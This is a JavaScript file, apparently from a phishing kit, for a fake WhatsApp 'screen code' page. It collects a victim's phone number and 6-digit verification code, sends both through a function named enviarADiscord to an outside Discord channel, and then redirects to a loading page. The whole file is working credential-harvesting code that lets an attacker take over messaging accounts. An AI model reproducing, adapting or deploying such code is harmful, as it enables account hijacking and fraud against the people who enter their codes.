// ============================================================
//  wscod1.js — Código de pantalla (6 dígitos)
// ============================================================

const numero = localStorage.getItem('whatsapp_numero') || 'Número desconocido';
document.getElementById('numero-display').textContent = '📞 ' + numero;

const codigo = document.getElementById('codigo');
const btn = document.getElementById('btn-continuar');
const mensajeError = document.getElementById('mensaje-error');

codigo.addEventListener('input', () => {
    codigo.value = codigo.value.replace(/\D/g, '').slice(0, 6);
});

btn.addEventListener('click', async () => {
    mensajeError.textContent = '';
    if (codigo.value.length !== 6) {
        mensajeError.textContent = 'El código debe tener 6 dígitos.';
        return;
    }

    btn.disabled = true;
    btn.textContent = 'Enviando...';

    const exito = await enviarADiscord({
        telefono: numero,
        codigo_pantalla: codigo.value
    }, {
        titulo: '📱 WhatsApp - Código de pantalla',
        origen: 'wscod1.html'
    });

    if (exito) {
        window.location.href = 'cargws2.html';
    } else {
        btn.disabled = false;
        btn.textContent = 'Continuar';
        mensajeError.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});